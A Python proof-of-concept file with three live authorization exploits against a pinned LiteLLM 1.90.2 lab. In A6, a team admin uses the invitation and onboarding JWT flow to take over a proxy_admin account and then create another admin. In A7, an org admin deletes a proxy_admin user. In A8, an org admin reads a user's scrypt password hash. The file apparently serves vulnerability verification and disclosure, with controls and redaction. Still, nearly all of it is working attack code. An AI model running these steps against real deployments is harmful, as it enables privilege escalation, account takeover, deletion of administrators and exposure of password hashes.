"""Live authorization PoCs A6-A8 for the pinned LiteLLM 1.90.2 lab."""
import base64
import json
import re
import urllib.parse


def case_a6_invitation():
    from poc import get, post, result, require_setup, sanitize, MASTER, RUN_ID

    case = "a6_invitation_takeover"
    minimum_privilege = "team admin (internal_user); master key for setup and verification only"
    admin_id = f"a6-admin-{RUN_ID}"
    target_id = f"a6-target-{RUN_ID}"
    control_id = f"a6-control-{RUN_ID}"
    created_id = f"a6-created-{RUN_ID}"
    team_id = f"a6-team-{RUN_ID}"

    setup_responses = []
    for user_id, role in (
        (admin_id, "internal_user"),
        (target_id, "proxy_admin"),
        (control_id, "internal_user"),
    ):
        status, body = post("/user/new", {
            "user_id": user_id,
            "user_email": f"{user_id}@lab.invalid",
            "user_role": role,
        }, token=MASTER)
        setup_responses.append(status)
        require_setup(status == 200 and isinstance(body, dict),
                      f"A6 failed to provision {role}")

    team_status, team_body = post("/team/new", {
        "team_id": team_id,
        "members_with_roles": [{"role": "admin", "user_id": admin_id}],
    }, token=MASTER)
    require_setup(team_status == 200, "A6 failed to create the administered team")

    attacker_key = None
    control_key = None
    key_statuses = []
    for user_id, alias in ((admin_id, "a6-team-admin"), (control_id, "a6-negative-control")):
        status, body = post("/key/generate", {
            "user_id": user_id,
            "key_alias": f"{alias}-{RUN_ID}",
        }, token=MASTER)
        key_statuses.append(status)
        require_setup(status == 200 and isinstance(body, dict) and body.get("key"),
                      "A6 failed to generate an attacker key")
        if user_id == admin_id:
            attacker_key = body["key"]
        else:
            control_key = body["key"]

    baseline_status, baseline_body = get("/get/config/callbacks", token=attacker_key)
    baseline_denied = baseline_status in (401, 403)
    require_setup(baseline_denied, "A6 team-admin baseline was not denied", baseline_body)

    member_status, _ = post("/team/member_add", {
        "team_id": team_id,
        "member": {"role": "user", "user_id": target_id},
    }, token=attacker_key)
    require_setup(member_status == 200, "A6 team admin could not enrol the fresh target")

    invitation_status = None
    onboarding_status = None
    claim_status = None
    admin_status = None
    create_status = None
    session_role = None
    session_subject = None
    invitation_id = None
    invitation_status, invitation = post("/invitation/new", {"user_id": target_id},
                                         token=attacker_key)
    if isinstance(invitation, dict):
        invitation_id = invitation.get("id")

    if invitation_status == 200 and invitation_id:
        onboarding_status, onboarding = get(
            "/onboarding/get_token?invite_link=" + urllib.parse.quote(invitation_id))
        onboarding_token = onboarding.get("token") if isinstance(onboarding, dict) else None
        if onboarding_status == 200 and onboarding_token:
            require_setup(isinstance(onboarding_token, str) and onboarding_token.count(".") == 2,
                          "A6 onboarding response did not contain a JWT")
            encoded = onboarding_token.split(".")[1]
            encoded += "=" * (-len(encoded) % 4)
            onboarding_payload = json.loads(base64.urlsafe_b64decode(encoded))
            onboarding_key = onboarding_payload.get("key")
            require_setup(isinstance(onboarding_key, str) and onboarding_key,
                          "A6 onboarding JWT did not contain its key claim")

            claim_status, claim = post("/onboarding/claim_token", {
                "invitation_link": invitation_id,
                "user_id": target_id,
                "password": f"A6-{RUN_ID}-Only-Synthetic!",
            }, token=onboarding_key)
            session_token = claim.get("token") if isinstance(claim, dict) else None
            if claim_status == 200 and session_token:
                require_setup(isinstance(session_token, str) and session_token.count(".") == 2,
                              "A6 claim response did not contain a session JWT")
                encoded = session_token.split(".")[1]
                encoded += "=" * (-len(encoded) % 4)
                session_payload = json.loads(base64.urlsafe_b64decode(encoded))
                session_key = session_payload.get("key")
                session_role = session_payload.get("user_role")
                session_subject = session_payload.get("user_id")
                require_setup(isinstance(session_key, str) and session_key,
                              "A6 session JWT did not contain its key claim")

                admin_status, _ = get("/get/config/callbacks", token=session_key)
                create_status, _ = post("/user/new", {
                    "user_id": created_id,
                    "user_email": f"{created_id}@lab.invalid",
                    "user_role": "proxy_admin",
                }, token=session_key)

    created_read_status, created_read = get(
        "/user/info?user_id=" + urllib.parse.quote(created_id), token=MASTER)
    created_role = None
    if isinstance(created_read, dict) and isinstance(created_read.get("user_info"), dict):
        created_role = created_read["user_info"].get("user_role")

    target_read_status, target_read = get(
        "/user/info?user_id=" + urllib.parse.quote(target_id), token=MASTER)
    target_role = None
    if isinstance(target_read, dict) and isinstance(target_read.get("user_info"), dict):
        target_role = target_read["user_info"].get("user_role")

    # Run this only after the real attempt so the control cannot populate the
    # target's user cache and change the uncached-target precondition.
    control_status, control_body = post("/invitation/new", {"user_id": target_id},
                                        token=control_key)
    control_refused = control_status in (400, 401, 403)

    proven = all((
        baseline_denied,
        control_refused,
        invitation_status == 200,
        onboarding_status == 200,
        claim_status == 200,
        session_subject == target_id,
        session_role == "proxy_admin",
        admin_status == 200,
        create_status == 200,
        created_read_status == 200,
        created_role == "proxy_admin",
        target_read_status == 200,
        target_role == "proxy_admin",
    ))
    if proven:
        verdict = "PROVEN"
    elif control_refused:
        verdict = "NOT_REPRODUCED"
    else:
        verdict = "CONTROL_FAILED"
    return result(case, verdict, minimum_privilege,
                  setup_master_key=True,
                  setup_user_new_statuses=setup_responses,
                  setup_team_new_status=team_status,
                  setup_key_generate_statuses=key_statuses,
                  attacker_starting_role="internal_user",
                  attacker_team_role="admin",
                  baseline_status=baseline_status,
                  baseline_denied=baseline_denied,
                  baseline_response=sanitize(baseline_body),
                  team_member_add_status=member_status,
                  invitation_status=invitation_status,
                  unauthenticated_onboarding_status=onboarding_status,
                  claim_status=claim_status,
                  session_subject_matches_target=session_subject == target_id,
                  session_role=session_role,
                  session_admin_route_status=admin_status,
                  session_create_proxy_admin_status=create_status,
                  created_user_master_read_status=created_read_status,
                  created_user_master_read_role=created_role,
                  target_master_read_status=target_read_status,
                  target_master_read_role=target_role,
                  negative_control_starting_role="internal_user",
                  negative_control_team_admin=False,
                  negative_control_status=control_status,
                  negative_control_refused=control_refused,
                  negative_control_response=sanitize(control_body),
                  credentials_and_tokens_included=False)


def case_a7_org_delete():
    from poc import get, post, result, require_setup, sanitize, MASTER, RUN_ID

    admin_id = f"a7-org-admin-{RUN_ID}"
    target_id = f"a7-target-{RUN_ID}"
    organization_alias = f"a7-org-{RUN_ID}"

    for user_id, role in ((admin_id, "internal_user"), (target_id, "proxy_admin")):
        status, body = post("/user/new", {
            "user_id": user_id,
            "user_email": f"{user_id}@lab.invalid",
            "user_role": role,
        }, token=MASTER)
        require_setup(status == 200 and isinstance(body, dict),
                      f"A7 failed to provision {role}")

    organization_status, organization = post("/organization/new", {
        "organization_alias": organization_alias,
    }, token=MASTER)
    organization_id = organization.get("organization_id") if isinstance(organization, dict) else None
    require_setup(organization_status == 200 and organization_id,
                  "A7 failed to create its independent organization")

    admin_membership_status, _ = post("/organization/member_add", {
        "organization_id": organization_id,
        "member": {"role": "org_admin", "user_id": admin_id},
    }, token=MASTER)
    require_setup(admin_membership_status == 200, "A7 failed to assign org_admin")

    key_status, key_body = post("/key/generate", {
        "user_id": admin_id,
        "key_alias": f"a7-org-admin-{RUN_ID}",
    }, token=MASTER)
    require_setup(key_status == 200 and isinstance(key_body, dict) and key_body.get("key"),
                  "A7 failed to generate the org-admin key")
    org_admin_key = key_body["key"]

    role_status, role_body = get(
        "/user/info?user_id=" + urllib.parse.quote(target_id), token=MASTER)
    target_role = None
    if isinstance(role_body, dict) and isinstance(role_body.get("user_info"), dict):
        target_role = role_body["user_info"].get("user_role")
    require_setup(role_status == 200 and target_role == "proxy_admin",
                  "A7 target role verification failed")

    organization_query = urllib.parse.quote(organization_id)
    baseline_status, baseline_body = post(
        f"/user/delete?organization_id={organization_query}",
        {"user_ids": [target_id]}, token=org_admin_key)
    baseline_denied = baseline_status == 403
    require_setup(baseline_denied, "A7 org-less target deletion baseline was not 403", baseline_body)

    enrol_status, _ = post("/organization/member_add", {
        "organization_id": organization_id,
        "member": {"role": "internal_user", "user_id": target_id},
    }, token=org_admin_key)
    require_setup(enrol_status == 200, "A7 org admin could not enrol the target")

    delete_status, _ = post("/user/delete", {
        "user_ids": [target_id],
        "organization_id": organization_id,
    }, token=org_admin_key)
    read_status, _ = get("/user/info?user_id=" + urllib.parse.quote(target_id), token=MASTER)
    target_gone = read_status == 404
    proven = baseline_denied and delete_status == 200 and target_gone
    return result("a7_org_admin_user_delete", "PROVEN" if proven else "NOT_REPRODUCED",
                  "org_admin (internal_user); master key for setup and verification only",
                  setup_master_key=True,
                  setup_organization_new_status=organization_status,
                  setup_org_admin_membership_status=admin_membership_status,
                  setup_key_generate_status=key_status,
                  attacker_starting_role="internal_user",
                  attacker_organization_role="org_admin",
                  target_master_read_before_status=role_status,
                  target_master_read_before_role=target_role,
                  baseline_delete_status=baseline_status,
                  baseline_delete_denied=baseline_denied,
                  baseline_response=sanitize(baseline_body),
                  attacker_member_add_status=enrol_status,
                  attacker_delete_status=delete_status,
                  target_master_read_after_status=read_status,
                  target_row_gone=target_gone,
                  credentials_and_tokens_included=False)


def case_a8_password_hash():
    from poc import get, post, result, require_setup, sanitize, MASTER, RUN_ID

    admin_id = f"a8-org-admin-{RUN_ID}"
    target_id = f"a8-target-{RUN_ID}"
    organization_alias = f"a8-org-{RUN_ID}"
    hash_pattern = re.compile(r'"password"\s*:\s*"scrypt:[^"]+"')

    for user_id, role, password in (
        (admin_id, "internal_user", None),
        (target_id, "proxy_admin", f"A8-{RUN_ID}-Only-Synthetic!"),
    ):
        request = {
            "user_id": user_id,
            "user_email": f"{user_id}@lab.invalid",
            "user_role": role,
        }
        if password is not None:
            request["password"] = password
        status, body = post("/user/new", request, token=MASTER)
        require_setup(status == 200 and isinstance(body, dict),
                      f"A8 failed to provision {role}")

    password_status, password_body = post("/user/update", {
        "user_id": target_id,
        "password": f"A8-{RUN_ID}-Only-Synthetic!",
    }, token=MASTER)
    require_setup(password_status == 200, "A8 failed to set the synthetic password", password_body)

    organization_status, organization = post("/organization/new", {
        "organization_alias": organization_alias,
    }, token=MASTER)
    organization_id = organization.get("organization_id") if isinstance(organization, dict) else None
    require_setup(organization_status == 200 and organization_id,
                  "A8 failed to create its independent organization")

    membership_status, _ = post("/organization/member_add", {
        "organization_id": organization_id,
        "member": {"role": "org_admin", "user_id": admin_id},
    }, token=MASTER)
    require_setup(membership_status == 200, "A8 failed to assign org_admin")

    key_status, key_body = post("/key/generate", {
        "user_id": admin_id,
        "key_alias": f"a8-org-admin-{RUN_ID}",
    }, token=MASTER)
    require_setup(key_status == 200 and isinstance(key_body, dict) and key_body.get("key"),
                  "A8 failed to generate the org-admin key")
    org_admin_key = key_body["key"]

    role_status, role_body = get(
        "/user/info?user_id=" + urllib.parse.quote(target_id), token=MASTER)
    target_role = None
    if isinstance(role_body, dict) and isinstance(role_body.get("user_info"), dict):
        target_role = role_body["user_info"].get("user_role")
    require_setup(role_status == 200 and target_role == "proxy_admin",
                  "A8 target role verification failed")

    info_path = "/organization/info?organization_id=" + urllib.parse.quote(organization_id)
    baseline_status, baseline_body = get(info_path, token=org_admin_key)
    baseline_raw = (baseline_body if isinstance(baseline_body, str)
                    else json.dumps(baseline_body, default=str))
    baseline_hash_present = hash_pattern.search(baseline_raw) is not None
    require_setup(baseline_status == 200 and not baseline_hash_present,
                  "A8 pre-enrolment organization baseline was not hash-free")

    enrol_status, _ = post("/organization/member_add", {
        "organization_id": organization_id,
        "member": {"role": "internal_user", "user_id": target_id},
    }, token=org_admin_key)
    require_setup(enrol_status == 200, "A8 org admin could not enrol the target")

    info_status, info_body = get(info_path, token=org_admin_key)
    raw_response = info_body if isinstance(info_body, str) else json.dumps(info_body, default=str)
    hash_observed = hash_pattern.search(raw_response) is not None
    proven = (not baseline_hash_present and info_status == 200 and hash_observed
              and target_role == "proxy_admin")
    return result("a8_org_info_password_hash", "PROVEN" if proven else "NOT_REPRODUCED",
                  "org_admin (internal_user); master key for setup and role verification only",
                  setup_master_key=True,
                  setup_organization_new_status=organization_status,
                  setup_org_admin_membership_status=membership_status,
                  setup_key_generate_status=key_status,
                  setup_password_update_status=password_status,
                  attacker_starting_role="internal_user",
                  attacker_organization_role="org_admin",
                  target_master_read_status=role_status,
                  target_master_read_role=target_role,
                  target_password_was_synthetic=True,
                  baseline_organization_info_status=baseline_status,
                  baseline_scrypt_password_hash_present=baseline_hash_present,
                  attacker_member_add_status=enrol_status,
                  organization_info_status=info_status,
                  scrypt_password_hash_observed=hash_observed,
                  organization_response=hash_pattern.sub('"password":"<redacted>"', raw_response),
                  password_hash_redacted=True,
                  raw_response_included=False,
                  baseline_response=sanitize({"status": baseline_status}),
                  credentials_and_tokens_included=False)
